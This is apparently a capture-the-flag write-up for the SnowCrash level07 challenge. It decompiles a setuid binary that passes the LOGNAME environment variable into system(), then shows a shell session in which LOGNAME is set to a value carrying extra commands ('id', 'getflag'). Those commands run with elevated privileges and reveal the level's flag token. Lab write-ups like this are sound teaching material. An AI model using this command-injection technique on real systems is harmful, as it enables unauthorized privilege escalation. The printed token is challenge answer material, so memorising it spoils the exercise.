Upon login we find a `SUID`'d binary named `level07` in the home directory.

```bash
level07@SnowCrash:~$ ls -la level07 
-rwsr-sr-x 1 flag07 level07 8805 Mar  5  2016 level07
```

Uploaded that binary into my machine and decompiled it and this was the result:

```c
void sub.dbg.main_8048514(void)

{
    uint uVar1;
    uint uStack_1c;
    uint uStack_18;
    uint uStack_14;
    
    //int main(int argc,char ** argv,char ** envp);
    uStack_18 = sym.imp.getegid();
    uStack_14 = sym.imp.geteuid();
    sym.imp.setresgid(uStack_18,uStack_18,uStack_18);
    sym.imp.setresuid(uStack_14,uStack_14,uStack_14);
    uStack_1c = 0;
    uVar1 = sym.imp.getenv("LOGNAME");
    sym.imp.asprintf(&uStack_1c,"/bin/echo %s ",uVar1);
    sym.imp.system(uStack_1c);
    return;
}
```

From the look of it, the binary executes `/bin/echo` with the argument of the command being passed as an environment variable.

We obviously can modify the environment variable content and inject commands into it, which is what i did to get the flag:

```bash
level07@SnowCrash:~$ env | grep LOGNAME
LOGNAME=level07
level07@SnowCrash:~$ ./level07
level07
level07@SnowCrash:~$ export LOGNAME="heker"
level07@SnowCrash:~$ ./level07
heker
level07@SnowCrash:~$ export LOGNAME="lol; id > /tmp/id ; getflag"
level07@SnowCrash:~$ ./level07
lol
Check flag.Here is your token : fiumuikeil55xe9cu4dood66h
level07@SnowCrash:~$ cat /tmp/id
uid=3007(flag07) gid=2007(level07) groups=3007(flag07),100(users),2007(level07)
```